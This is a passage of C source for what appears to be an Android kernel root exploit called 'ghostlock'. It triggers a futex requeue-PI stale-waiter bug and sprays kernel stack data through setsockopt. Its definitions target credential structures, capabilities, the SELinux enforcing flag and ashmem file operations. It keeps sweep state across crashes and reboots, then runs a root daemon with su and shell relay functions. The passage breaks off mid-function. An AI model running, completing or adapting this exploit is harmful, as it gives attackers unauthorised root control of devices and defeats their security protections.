#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stddef.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <poll.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef __NR_perf_event_open
#define __NR_perf_event_open 241
#endif

#include "gl_arch.h"

#if STAMP_COMPAT
#define STAMP_BUF stamp_user
#else
#define STAMP_BUF stamp_buf
#endif
#include "gl_log.h"
#include "gl_profile.h"
#include "gl_shell.h"
#include "gl_slide.h"

#ifdef GL_STATIC_LIBC
__asm__(".section .tbss,\"awT\",%nobits\n.balign 64\n.previous");
#endif

static struct gl_profile g_profile;

#define INIT_TASK (g_profile.addr.init_task)
#define PI_TASK (g_profile.addr.pi_task)
#define INIT_TASK_TASKS (INIT_TASK + g_profile.layout.task_tasks_off)
#define TASK_TASKS_OFF (g_profile.layout.task_tasks_off)
#define TASK_REAL_CRED_OFF (g_profile.layout.task_real_cred_off)
#define TASK_CRED_OFF (g_profile.layout.task_cred_off)
#define TASK_COMM_OFF (g_profile.layout.task_comm_off)
#define TSK_PRIO_SEED (g_profile.layout.task_prio_off)
#define TSK_PI_ZERO_LO (g_profile.layout.task_pi_zero_off)
#define TSK_PI_ZERO_HI (g_profile.layout.task_pi_zero_end_off)
#define TSK_PI_ANCHOR (g_profile.layout.task_pi_blocked_off)
#define PROFILE_THUMB (g_profile.exploit.thumb)
#define MM_OBJS (g_profile.exploit.mm_objs)
#define MM_SLAB_SHIFT (g_profile.exploit.mm_slab_shift)
#define MM_SLAB_SIZE (1u << (g_profile.exploit.mm_slab_shift))
#define MM_HARDCODE (g_profile.addr.mm_hardcode)
#define ASHMEM_FOPS (g_profile.addr.ashmem_fops)
#define ASHMEM_MISC_FOPS (g_profile.addr.ashmem_misc_fops)
#define ASHMEM_OPEN (g_profile.addr.ashmem_open)
#define ASHMEM_RELEASE (g_profile.addr.ashmem_release)
#define ASHMEM_IOCTL (g_profile.addr.ashmem_ioctl)
#define ASHMEM_MMAP (g_profile.addr.ashmem_mmap)
#define CONFIGFS_READ_FILE (g_profile.addr.configfs_read_file)
#define CONFIGFS_WRITE_FILE (g_profile.addr.configfs_write_file)
#define SELINUX_ENFORCING (g_profile.addr.selinux_enforcing)
#define ASHMEM_NAME_LEN 256
#define ASHMEM_NAME_PREFIX_LEN 11u
#define __ASHMEMIOC 0x77
#define ASHMEM_SET_NAME _IOW(__ASHMEMIOC, 1, char[ASHMEM_NAME_LEN])
#define STAMP_SETTLE_US 4000u
#define STAMP_PRIO_BASE 120
#define STAMP_NICE_A 19
#define STAMP_NICE_B 18
#define STAMP_WAIT_MS 30000u
#define WAITER_CORE (g_profile.exploit.waiter_core)
#define CONSUMER_CORE (g_profile.exploit.consumer_core)
#define CONSUMER_DELAY_US (g_profile.exploit.consumer_delay_us)
#define ROOT_SOCK_NAME "ghostlock"

#define CRED_UID_OFF 0x04u
#define CRED_IDS_LEN 0x20u
#define CRED_CAPS_OFF 0x28u
#define CRED_CAP_SETS 5u
#define CRED_IDENTITY_LEN (CRED_CAPS_OFF + CRED_CAP_SETS * 8u - CRED_UID_OFF)
#define CRED_WINDOW 0x60u
#define CAP_FULL_LO 0xffffffffu
#define CAP_FULL_HI 0x0000003fu
#define SELINUX_WINDOW 0x20u
#define KRW_WINDOW_MAX 0x60u
#define FOPS_WINDOW 0x20u

static uint64_t g_leak_anchor;
static uint64_t g_leak_slide;
static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_tid, waiter_ready, waiter_waiting, owner_started;
static atomic_int consumer_go, consumer_done, consumer_launch;
#if STAMP_SWEEP_METHODS
static atomic_long g_wrq_rc;
static atomic_int g_wrq_errno, g_wrq_done;
#endif
static atomic_int stamp_fresh;
static uint8_t stamp_buf[STAMP_LEN];
#if STAMP_COMPAT
static uint8_t stamp_user[STAMP_USER_LEN];
#endif
static int stamp_sock = -1;
static int root_listener = -1;
static int bind_listener = -1;
static int lm_listener = -1;
static int g_is_amazon = 0;
static int g_krw_fd = -1;
static int g_stamp_offset = -1;
static int g_stamp_hit = -1;
static unsigned g_stamp_probes;
#if STAMP_SWEEP_METHODS
static int g_stamp_method;
static int g_stamp_validated = -1;
static unsigned g_stamp_attempted;
static unsigned g_stamp_cursor = STAMP_SWEEP_METHODS ? STAMP_OFFSET_HINT : 0u;
static unsigned g_stamp_resume;
static unsigned g_stamp_deaths;
static unsigned g_stamp_passes;
static unsigned g_stamp_hint_tries;
static int g_stamp_exhausted;

struct stamp_method {
    const char *name;
    int family;
    int type;
    int proto;
    int level;
};

static const struct stamp_method stamp_methods[] = {
    {"ipv4 udp", AF_INET, SOCK_DGRAM, IPPROTO_UDP, IPPROTO_IP},
    {"ipv4 ping", AF_INET, SOCK_DGRAM, IPPROTO_ICMP, IPPROTO_IP},
    {"ipv4 stream", AF_INET, SOCK_STREAM, 0, IPPROTO_IP},
    {"ipv4 raw", AF_INET, SOCK_RAW, IPPROTO_RAW, IPPROTO_IP},
    {"ipv6 dgram", AF_INET6, SOCK_DGRAM, 0, IPPROTO_IPV6},
    {"ipv6 stream", AF_INET6, SOCK_STREAM, 0, IPPROTO_IPV6},
    {"ipv6 raw", AF_INET6, SOCK_RAW, IPPROTO_RAW, IPPROTO_IPV6},
};

#define STAMP_METHODS (sizeof(stamp_methods) / sizeof(stamp_methods[0]))
#endif

#if !STAMP_SWEEP_METHODS
static unsigned g_stamp_cursor;
static int g_stamp_pin = -1;
static unsigned g_stamp_pin_boots;
static int g_stamp_sync;
static int g_stamp_fast;
static unsigned g_stamp_step = STAMP_STEP;
static unsigned g_stamp_pin_budget = STAMP_PIN_BOOTS;
#endif

struct local_sched_attr {
    uint32_t size, policy;
    uint64_t flags;
    int32_t nice;
    uint32_t priority;
    uint64_t runtime, deadline, period;
};

static gl_word fops_fn(gl_word address) {
    return PROFILE_THUMB ? (gl_word)(address | 1u) : address;
}

static void pin_core(unsigned core) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(core, &set);
    syscall(__NR_sched_setaffinity, 0, sizeof(set), &set);
}

static long set_nice(int tid, int nice) {
    struct local_sched_attr a;
    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.policy = SCHED_BATCH;
    a.nice = nice;
    return syscall(__NR_sched_setattr, tid, &a, 0);
}

#if !STAMP_SWEEP_METHODS
static const char *stamp_state_path(void) {
    const char *env = getenv("GHOSTLOCK_STATE");
    if (env && *env)
        return env;
    return "/data/local/tmp/.ghostlock_stamp_arm32";
}

static void stamp_state_save(void) {
    char line[96];
    int n = snprintf(line, sizeof(line), "gla2 %d %u %d %u\n", g_stamp_offset, g_stamp_cursor,
                     g_stamp_pin, g_stamp_pin_boots);
    if (n <= 0)
        return;
    int fd = open(stamp_state_path(), O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0)
        return;
    if (write(fd, line, (size_t)n) == n)
        fsync(fd);
    close(fd);
}

static void stamp_state_load(void) {
    char line[96];
    int fd = open(stamp_state_path(), O_RDONLY);
    if (fd < 0)
        return;
    ssize_t got = read(fd, line, sizeof(line) - 1);
    close(fd);
    if (got <= 0)
        return;
    line[got] = 0;
    int offset = -1;
    unsigned cursor = 0;
    int pin = -1;
    unsigned pin_boots = 0;
    if (sscanf(line, "gla2 %d %u %d %u", &offset, &cursor, &pin, &pin_boots) == 4) {
        if (offset >= 0 && offset + (int)STAMP_WAITER_LEN <= (int)STAMP_LEN)
            g_stamp_offset = offset;
        if (cursor + STAMP_WAITER_LEN <= STAMP_LEN)
            g_stamp_cursor = cursor;
        if (pin >= 0 && pin + (int)STAMP_WAITER_LEN <= (int)STAMP_LEN) {
            g_stamp_pin = pin;
            if (pin_boots <= STAMP_PIN_BOOTS)
                g_stamp_pin_boots = pin_boots;
        }
    } else {
        info("no usable stamp state, starting over");
    }
}

static int prepare_stack_stamp(void) {
    const char *env;
    if (getenv("GHOSTLOCK_STAMP_RESET"))
        unlink(stamp_state_path());
    else
        stamp_state_load();
    if ((env = getenv("GHOSTLOCK_STAMP_OFFSET"))) {
        int v = atoi(env);
        g_stamp_offset = (v >= 0 && v + (int)STAMP_WAITER_LEN <= (int)STAMP_LEN) ? v : -1;
        g_stamp_pin = -1;
    }
    if (g_profile.exploit.stamp_sync) {
        g_stamp_sync = 1;
        info("stamp handshake enabled, holding each stamp stable for the walk");
    }
    if (g_profile.exploit.stamp_sweep_fast) {
        g_stamp_fast = 1;
        g_stamp_step = 8u;
        g_stamp_pin_budget = 2u;
        if (g_profile.exploit.stamp_step >= STAMP_STEP && g_profile.exploit.stamp_step < STAMP_LEN)
            g_stamp_step = g_profile.exploit.stamp_step;
        if (g_profile.exploit.stamp_pin_budget >= 1u && g_profile.exploit.stamp_pin_budget <= STAMP_PIN_BOOTS)
            g_stamp_pin_budget = g_profile.exploit.stamp_pin_budget;
        if (g_stamp_offset < 0 && g_stamp_pin < 0 && g_stamp_cursor == 0u &&
            STAMP_OFFSET_HINT + STAMP_WAITER_LEN <= STAMP_LEN)
            g_stamp_cursor = STAMP_OFFSET_HINT;
        info("fast sweep enabled, step %u, abandoning a stuck offset after %u boots, from offset %u",
             g_stamp_step, g_stamp_pin_budget, g_stamp_cursor);
    }
    stamp_sock = socket(AF_INET6, SOCK_DGRAM, 0);
    if (stamp_sock < 0)
        return 0;
    if (g_stamp_offset >= 0)
        info("resuming at learned stamp offset %d", g_stamp_offset);
    else if (g_stamp_pin >= 0)
        info("resuming pinned stamp offset %d, boot %u of %u", g_stamp_pin,
             g_stamp_pin_boots + 1u, g_stamp_pin_budget);
    else if (g_stamp_cursor)
        info("resuming scan at offset %u", g_stamp_cursor);
    return 1;
}
#else
struct gl_perf_attr {
    uint32_t type, size;
    uint64_t config, sample_period, sample_type, read_format, flags;
    uint32_t wakeup_events, bp_type;
    uint64_t config1, config2, branch_sample_type, sample_regs_user;
    uint32_t sample_stack_user;
    int32_t clockid;
    uint64_t sample_regs_intr;
    uint32_t aux_watermark;
    uint16_t sample_max_stack, reserved_2;
};

static void report_perf_access(void) {
    char buf[32] = {0};
    int paranoid = -99;
    int fd = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY);
    if (fd >= 0) {
        ssize_t got = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (got > 0)
            paranoid = atoi(buf);
    }
    struct gl_perf_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = 1;
    attr.size = 112;
    attr.config = 1;
    attr.sample_period = 100000;
    attr.sample_type = (1u << 0) | (1u << 1) | (1u << 18);
    attr.flags = 0x11;
    attr.sample_regs_intr = 1ull << 31;
    errno = 0;
    int pf = (int)syscall(__NR_perf_event_open, &attr, syscall(__NR_gettid), -1, -1, 0ul);
    if (pf >= 0) {
        close(pf);
        good("perf register sampling allowed, paranoid %d", paranoid);
    } else {
        info("perf register sampling refused, errno %d, paranoid %d", errno, paranoid);
    }
}

static const char *stamp_state_path(void) {
    const char *env = getenv("GHOSTLOCK_STATE");
    if (env && *env)
        return env;
#if STAMP_COMPAT
    return "/data/local/tmp/.ghostlock_stamp_compat";
#else
    return "/data/local/tmp/.ghostlock_stamp_native";
#endif
}

static void stamp_drop_method(void) {
    g_stamp_validated = -1;
    g_stamp_cursor = STAMP_OFFSET_HINT;
    g_stamp_resume = 0;
    g_stamp_deaths = 0;
    g_stamp_passes = 0;
    g_stamp_hint_tries = 0;
}

static void stamp_state_save(void) {
    char line[128];
    int n = snprintf(line, sizeof(line), "gl6 %u %d %d %u %u %u %u %u\n", g_stamp_attempted,
                     g_stamp_validated, g_stamp_offset, g_stamp_cursor, g_stamp_resume,
                     g_stamp_deaths, g_stamp_passes, g_stamp_hint_tries);
    if (n <= 0)
        return;
    int fd = open(stamp_state_path(), O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0)
        return;
    if (write(fd, line, (size_t)n) == n)
        fsync(fd);
    close(fd);
}

static void stamp_state_load(void) {
    char line[128];
    int fd = open(stamp_state_path(), O_RDONLY);
    if (fd < 0)
        return;
    ssize_t got = read(fd, line, sizeof(line) - 1);
    close(fd);
    if (got <= 0)
        return;
    line[got] = 0;
    unsigned attempted = 0;
    int validated = -1;
    int offset = -1;
    unsigned cursor = 0;
    unsigned resume = 0;
    unsigned deaths = 0;
    unsigned passes = 0;
    unsigned hint_tries = 0;
    if (sscanf(line, "gl6 %u %d %d %u %u %u %u %u", &attempted, &validated, &offset, &cursor,
               &resume, &deaths, &passes, &hint_tries) >= 7) {
        if (hint_tries <= STAMP_HINT_TRIES)
            g_stamp_hint_tries = hint_tries;
        g_stamp_deaths = deaths;
        if (passes < STAMP_METHOD_PASSES)
            g_stamp_passes = passes;
        if (resume + STAMP_WAITER_LEN <= STAMP_LEN)
            g_stamp_resume = resume;
        if (cursor + STAMP_WAITER_LEN <= STAMP_LEN)
            g_stamp_cursor = cursor;
    } else {
        info("no usable stamp state, starting over");
        return;
    }
    if (attempted <= STAMP_METHODS)
        g_stamp_attempted = attempted;
    if (validated >= 0 && validated < (int)STAMP_METHODS)
        g_stamp_validated = validated;
    if (offset >= 0 && offset + (int)STAMP_WAITER_LEN <= (int)STAMP_LEN)
        g_stamp_offset = offset;
    if (g_stamp_offset < 0 && g_stamp_hint_tries == 0 && g_stamp_cursor > STAMP_OFFSET_HINT) {
        info("rewinding the sweep to offset %u, it never got its retries", STAMP_OFFSET_HINT);
        g_stamp_cursor = STAMP_OFFSET_HINT;
        g_stamp_resume = 0;
    }
}

static int prepare_stack_stamp(void) {
    const char *env;
    if (getenv("GHOSTLOCK_STAMP_RESET"))
        unlink(stamp_state_path());
    else
        stamp_state_load();
    if ((env = getenv("GHOSTLOCK_STAMP_METHOD"))) {
        int v = atoi(env);
        if (v >= 0 && v < (int)STAMP_METHODS) {
            g_stamp_validated = v;
            g_stamp_attempted = (unsigned)v + 1u;
        }
    }
    if ((env = getenv("GHOSTLOCK_STAMP_OFFSET"))) {
        int v = atoi(env);
        g_stamp_offset = (v >= 0 && v + (int)STAMP_WAITER_LEN <= (int)STAMP_LEN) ? v : -1;
    }
    if (g_stamp_offset < 0 && g_profile.exploit.stamp_cursor &&
        g_profile.exploit.stamp_cursor + STAMP_WAITER_LEN <= STAMP_LEN) {
        g_stamp_cursor = g_profile.exploit.stamp_cursor;
        g_stamp_resume = 0;
    }
    if (g_stamp_offset < 0 && (env = getenv("GHOSTLOCK_STAMP_CURSOR"))) {
        int v = atoi(env);
        if (v >= 0 && v + (int)STAMP_WAITER_LEN <= (int)STAMP_LEN) {
            g_stamp_cursor = (unsigned)v;
            g_stamp_resume = 0;
        }
    }
    unsigned first = g_stamp_validated >= 0 ? (unsigned)g_stamp_validated : g_stamp_attempted;
    for (unsigned i = first; i < STAMP_METHODS; i++) {
        const struct stamp_method *m = &stamp_methods[i];
        int fd = socket(m->family, m->type, m->proto);
        if (fd >= 0) {
            stamp_sock = fd;
            g_stamp_method = (int)i;
            break;
        }
        info("stamp method %u, %s, will not open, errno %d", i, m->name, errno);
        if (g_stamp_validated >= 0)
            break;
        g_stamp_attempted = i + 1u;
        stamp_state_save();
    }
    if (stamp_sock < 0) {
        if (g_stamp_attempted >= STAMP_METHODS) {
            bad("all %u stamp methods tried, none covered the waiter",
                (unsigned)STAMP_METHODS);
            info("remove %s to search again", stamp_state_path());
            g_stamp_exhausted = 1;
        }
        return 0;
    }
    info("stamp method %d of %u, %s, level %d%s", g_stamp_method, (unsigned)STAMP_METHODS,
         stamp_methods[g_stamp_method].name, stamp_methods[g_stamp_method].level,
         g_stamp_validated == g_stamp_method ? ", proven" : "");
    return 1;
}
#endif

static void stamp_fill(unsigned off, int nice) {
    uint32_t idle = (uint32_t)(STAMP_PRIO_BASE + nice);
    for (unsigned i = 0; i + 4 <= STAMP_LEN; i += 4)
        memcpy(stamp_buf + i, &idle, sizeof(idle));
    if (off + STAMP_WAITER_LEN <= STAMP_LEN)
        memcpy(stamp_buf + off, payload, STAMP_WAITER_LEN);
#if STAMP_COMPAT
    memcpy(stamp_user, stamp_buf, STAMP_KGAP_AT);
    memcpy(stamp_user + STAMP_KGAP_AT, stamp_buf + STAMP_KGAP_AT + STAMP_KGAP_LEN,
           STAMP_USER_LEN - STAMP_KGAP_AT);
#endif
}

static void stamp_stack(void) {
    atomic_store(&consumer_go, 1);
    while (!atomic_load(&consumer_launch))
        __asm__ volatile("yield" ::: "memory");
#if STAMP_SWEEP_METHODS
    int level = stamp_methods[g_stamp_method].level;
#else
    const int level = IPPROTO_IPV6;
#endif
#if STAMP_SWEEP_METHODS
    while (!atomic_load(&consumer_done)) {
        setsockopt(stamp_sock, level, MCAST_JOIN_SOURCE_GROUP, STAMP_BUF, STAMP_USER_LEN);
        atomic_store(&stamp_fresh, 1);
        while (atomic_load(&stamp_fresh) && !atomic_load(&consumer_done))
            __asm__ volatile("yield" ::: "memory");
    }
#else
    if (g_stamp_sync) {
        while (!atomic_load(&consumer_done)) {
            setsockopt(stamp_sock, level, MCAST_JOIN_SOURCE_GROUP, stamp_buf, STAMP_LEN);
            atomic_store(&stamp_fresh, 1);
            while (atomic_load(&stamp_fresh) && !atomic_load(&consumer_done))
                __asm__ volatile("yield" ::: "memory");
        }
    } else {
        while (!atomic_load(&consumer_done))
            setsockopt(stamp_sock, level, MCAST_JOIN_SOURCE_GROUP, stamp_buf, STAMP_LEN);
    }
#endif
    for (;;)
        __asm__ volatile("yield" ::: "memory");
}

static void *waiter_fn(void *unused) {
    (void)unused;
    pin_core(WAITER_CORE);
    int tid = (int)syscall(__NR_gettid);
    atomic_store(&waiter_tid, tid);
    if (syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0)) {
        bad("waiter could not take the chain lock, errno %d", errno);
        return NULL;
    }
    atomic_store(&waiter_ready, 1);
    while (!atomic_load(&owner_started))
        usleep(1000);
    struct timespec timeout;
    syscall(__NR_clock_gettime, CLOCK_MONOTONIC, &timeout);
    timeout.tv_sec += 5;
    atomic_store(&waiter_waiting, 1);
#if STAMP_SWEEP_METHODS
    errno = 0;
    long wrq = syscall(__NR_futex, &f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
    int wrq_errno = errno;
    atomic_store(&g_wrq_rc, wrq);
    atomic_store(&g_wrq_errno, wrq_errno);
    atomic_store(&g_wrq_done, 1);
    info("requeue returned %ld, errno %d", wrq, wrq_errno);
#else
    syscall(__NR_futex, &f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
#endif
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    stamp_stack();
    return NULL;
}

static void *owner_fn(void *unused) {
    (void)unused;
    if (syscall(__NR_futex, &f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0)) {
        bad("owner could not take the target lock, errno %d", errno);
        return NULL;
    }
    while (!atomic_load(&waiter_ready))
        usleep(1000);
    atomic_store(&owner_started, 1);
    syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    for (;;)
        sleep(60);
}

static int find_fake_fops_word(unsigned off, gl_word value);
static int patch_client_credentials(int client_fd, const char *comm);

static int stamp_probe(int tid, unsigned off) {
    int nice = (g_stamp_probes % 2) ? STAMP_NICE_B : STAMP_NICE_A;
    stamp_fill(off, nice);
    usleep(STAMP_SETTLE_US);
    errno = 0;
    if (off >= STAMP_LEN)
        info("probe %u, no waiter stamped, every word is prio %d", g_stamp_probes,
             STAMP_PRIO_BASE + nice);
    else
        info("probe %u, waiter at %u of %u, prio %d", g_stamp_probes, off, STAMP_LEN,
             STAMP_PRIO_BASE + nice);
#if STAMP_SWEEP_METHODS
    atomic_store(&stamp_fresh, 0);
    for (unsigned spin = 0; spin < STAMP_HANDSHAKE_SPINS; spin++) {
        if (atomic_load(&stamp_fresh))
            break;
        __asm__ volatile("yield" ::: "memory");
    }
    if (!atomic_load(&stamp_fresh))
        bad("probe %u got no fresh stamp", g_stamp_probes);
#endif
#if !STAMP_SWEEP_METHODS
    if (g_stamp_sync && off < STAMP_LEN) {
        atomic_store(&stamp_fresh, 0);
        for (unsigned spin = 0; spin < STAMP_HANDSHAKE_SPINS; spin++) {
            if (atomic_load(&stamp_fresh))
                break;
            __asm__ volatile("yield" ::: "memory");
        }
        if (!atomic_load(&stamp_fresh))
            bad("probe %u got no fresh stamp", g_stamp_probes);
    }
#endif
    long ret = set_nice(tid, nice);
    usleep(CONSUMER_DELAY_US);
    g_stamp_probes++;
    if (ret)
        bad("stamp offset %u refused by sched_setattr, errno %d", off, errno);
    int hit;
    if (g_leak_mode) {
        uint64_t slide = gl_bootid_read_slide(g_leak_anchor);
        if (slide != GL_SLIDE_BAD) {
            g_leak_slide = slide;
            hit = (int)off;
        } else {
            hit = -1;
        }
    } else {
        hit = find_fake_fops_word(STAMP_FOPS_WITNESS, ASHMEM_MISC_FOPS);
    }
    info("probe %u survived, witness %d", g_stamp_probes - 1, hit);
#if STAMP_SWEEP_METHODS
    atomic_store(&stamp_fresh, 0);
#endif
#if !STAMP_SWEEP_METHODS
    if (g_stamp_sync)
        atomic_store(&stamp_fresh, 0);
#endif
    return hit;
}

static void *consumer_fn(void *unused) {
    (void)unused;
    pin_core(CONSUMER_CORE);
    int tid;
    while (!(tid = atomic_load(&waiter_tid)))
        usleep(1000);
    while (!atomic_load(&consumer_go)) {
    }
    atomic_store(&consumer_launch, 1);
    usleep(CONSUMER_DELAY_US);
#if STAMP_SWEEP_METHODS
    if (atomic_load(&g_wrq_done) && atomic_load(&g_wrq_rc) == 0) {
        bad("requeue left no stale waiter, nothing to probe");
        atomic_store(&consumer_done, 1);
        return NULL;
    }
#endif
#if STAMP_SWEEP_METHODS
    if (g_stamp_validated != g_stamp_method) {
        g_stamp_attempted = (unsigned)g_stamp_method + 1u;
        g_stamp_deaths = 0;
        g_stamp_passes = 0;
        stamp_state_save();
        stamp_probe(tid, STAMP_LEN);
        g_stamp_validated = g_stamp_method;
        stamp_state_save();
        good("method %d covers the waiter", g_stamp_method);
    }
    if (g_stamp_offset >= 0) {
        for (unsigned try = 0; try < STAMP_OFFSET_RETRIES; try++) {
            g_stamp_hit = stamp_probe(tid, (unsigned)g_stamp_offset);
            if (g_stamp_hit >= 0)
                break;
        }
    } else {
        info("probing the stale waiter from offset %u", g_stamp_cursor);
        int hit = -1;
        if (g_stamp_deaths >= STAMP_METHOD_BUDGET) {
            bad("method %d spent %u probes with no hit", g_stamp_method, g_stamp_deaths);
            stamp_drop_method();
            stamp_state_save();
            atomic_store(&consumer_done, 1);
            return NULL;
        }
        unsigned off = g_stamp_cursor;
        while (off + STAMP_WAITER_LEN <= STAMP_LEN) {
            unsigned next = off + STAMP_STEP;
            if (off == STAMP_OFFSET_HINT && g_stamp_hint_tries + 1u < STAMP_HINT_TRIES) {
                g_stamp_hint_tries++;
                next = off;
            } else if (g_stamp_resume > next) {
                next = g_stamp_resume;
            }
            g_stamp_cursor = next;
            g_stamp_resume = 0;
            g_stamp_deaths++;
            stamp_state_save();
            hit = stamp_probe(tid, off);
            if (hit >= 0) {
                g_stamp_offset = (int)off;
                g_stamp_hit = hit;
                break;
            }
            off = next;
        }
        if (hit < 0) {
            if (g_stamp_passes + 1u < STAMP_METHOD_PASSES) {
                g_stamp_passes++;
                g_stamp_cursor = 0;
                g_stamp_resume = 0;
                info("method %d swept its whole window, sweeping it again", g_stamp_method);
            } else {
                bad("method %d swept its window %u times with no hit", g_stamp_method,
                    g_stamp_passes + 1u);
                stamp_drop_method();
            }
        }
        stamp_state_save();
    }
#else
    if (g_stamp_fast && g_stamp_offset < 0 && g_stamp_pin >= 0 &&
        g_stamp_pin_boots >= g_stamp_pin_budget) {
        info("pinned offset %d stayed fatal for %u boots, stepping the scan past it",
             g_stamp_pin, g_stamp_pin_boots);
        g_stamp_cursor = (unsigned)g_stamp_pin + g_stamp_step;
        if (g_stamp_cursor + STAMP_WAITER_LEN > STAMP_LEN)
            g_stamp_cursor = 0;
        g_stamp_pin = -1;
        g_stamp_pin_boots = 0;
        stamp_state_save();
    }
    if (g_stamp_offset >= 0) {
        for (unsigned attempt = 0; attempt < STAMP_OFFSET_RETRIES; attempt++) {
            g_stamp_hit = stamp_probe(tid, (unsigned)g_stamp_offset);
            if (g_stamp_hit >= 0)
                break;
        }
    } else if (g_stamp_pin >= 0) {
        g_stamp_pin_boots++;
        stamp_state_save();
        info("retrying pinned stamp offset %d, boot %u of %u", g_stamp_pin, g_stamp_pin_boots,
             g_stamp_pin_budget);
        for (unsigned attempt = 0; attempt < STAMP_OFFSET_RETRIES; attempt++) {
            int hit = stamp_probe(tid, (unsigned)g_stamp_pin);
            if (hit >= 0) {
                g_stamp_offset = g_stamp_pin;
                g_stamp_hit = hit;
                g_stamp_pin = -1;
                g_stamp_pin_boots = 0;
                stamp_state_save();
                break;
            }
        }
        if (g_stamp_pin >= 0 && g_stamp_pin_boots >= g_stamp_pin_budget) {
            info("pinned offset %d gave no hit, resuming the scan past it", g_stamp_pin);
            g_stamp_cursor = (unsigned)g_stamp_pin + g_stamp_step;
            g_stamp_pin = -1;
            g_stamp_pin_boots = 0;
            stamp_state_save();
        }
    } else {
        info("scanning for the stale waiter from offset %u", g_stamp_cursor);
        int hit = -1;
        unsigned off = g_stamp_cursor;
        while (off + STAMP_WAITER_LEN <= STAMP_LEN) {
            g_stamp_cursor = off;
            g_stamp_pin = (int)off;
            g_stamp_pin_boots = 0;
            stamp_state_save();
            hit = stamp_probe(tid, off);
            if (hit >= 0) {
                g_stamp_offset = (int)off;
                g_stamp_hit = hit;
                g_stamp_pin = -1;
                stamp_state_save();
                break;
            }
            g_stamp_pin = -1;
            off += g_stamp_step;
            g_stamp_cursor = off;
            stamp_state_save();
        }
        if (hit < 0 && off + STAMP_WAITER_LEN > STAMP_LEN) {
            info("scanned the whole window with no panic, restarting the scan");
            g_stamp_cursor = 0;
            g_stamp_pin = -1;
            g_stamp_pin_boots = 0;
            stamp_state_save();
        }
    }
#endif
    if (g_stamp_hit < 0)
        bad("no stamp offset reached the waiter in %u probes", g_stamp_probes);
    atomic_store(&consumer_done, 1);
    return NULL;
}

static int root_connect(void) {
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    if (fd < 0 || connect(fd, (struct sockaddr *)&sa, salen) < 0) {
        bad("no root daemon on @%s, %s", ROOT_SOCK_NAME, strerror(errno));
        bad("root is gone, run the exploit again from a clean boot");
        if (fd >= 0)
            close(fd);
        return -1;
    }
    return fd;
}

static int root_daemon_present(void) {
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0)
        return 0;
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    int present = connect(fd, (struct sockaddr *)&sa, salen) == 0;
    close(fd);
    return present;
}

static int root_su_patch(const char *comm) {
    int fd = root_connect();
    if (fd < 0)
        return 0;
    int status = gl_shell_patch_request(fd, comm);
    close(fd);
    return !status && getuid() == 0 && geteuid() == 0;
}

static int root_shell_client(void) {
    int fd = root_connect();
    if (fd < 0)
        return 1;
    int status = gl_shell_relay(fd);
    close(fd);
    return status < 0 ? 1 : status;
}

static int root_command(int count, char **words) {
    int fd = root_connect();
    if (fd < 0)
        return 1;
    int status = gl_shell_command(fd, count, words);
    close(fd);
    return status < 0 ? 1 : status;
}

static int root_su(int argc, char **argv) {
    int i = 1;
    while (i < argc) {
        const char *word = argv[i];
        if (!strcmp(word, "-c") || !strcmp(word, "--command")) {
            i++;
            break;
        }
        if (word[0] == '-') {
            i++;
            continue;
        }
        i++;
        break;
    }
    int interactive = i >= argc;

    char comm[20], saved[20] = {0};
    prctl(PR_GET_NAME, saved, 0, 0, 0);
    gl_shell_unique_comm(comm, sizeof(comm));
    prctl(PR_SET_NAME, comm, 0, 0, 0);
    int patched = root_su_patch(comm);
    prctl(PR_SET_NAME, saved, 0, 0, 0);
    if (patched) {
        if (interactive)
            gl_shell_exec_shell();
        else
            gl_shell_exec_command(argc - i, argv + i);
        return 127;
    }

    if (interactive)
        return root_shell_client();
    return root_command(argc - i, argv + i);
}

static int root_menu(void) {
    const char *menu = gl_shell_write_menu();
    if (!menu) {
        bad("cannot write the menu script, errno %d", errno);
        return 1;
    }
    if (getuid() == 0 && geteuid() == 0) {
        gl_shell_exec_menu();
        return 127;
    }
    if (!root_daemon_present())
        return -1;
    char comm[20], saved[20] = {0};
    prctl(PR_GET_NAME, saved, 0, 0, 0);
    gl_shell_unique_comm(comm, sizeof(comm));
    prctl(PR_SET_NAME, comm, 0, 0, 0);
    int patched = root_su_patch(comm);
    prctl(PR_SET_NAME, saved, 0, 0, 0);
    if (patched) {
        gl_shell_exec_menu();
        return 127;
    }
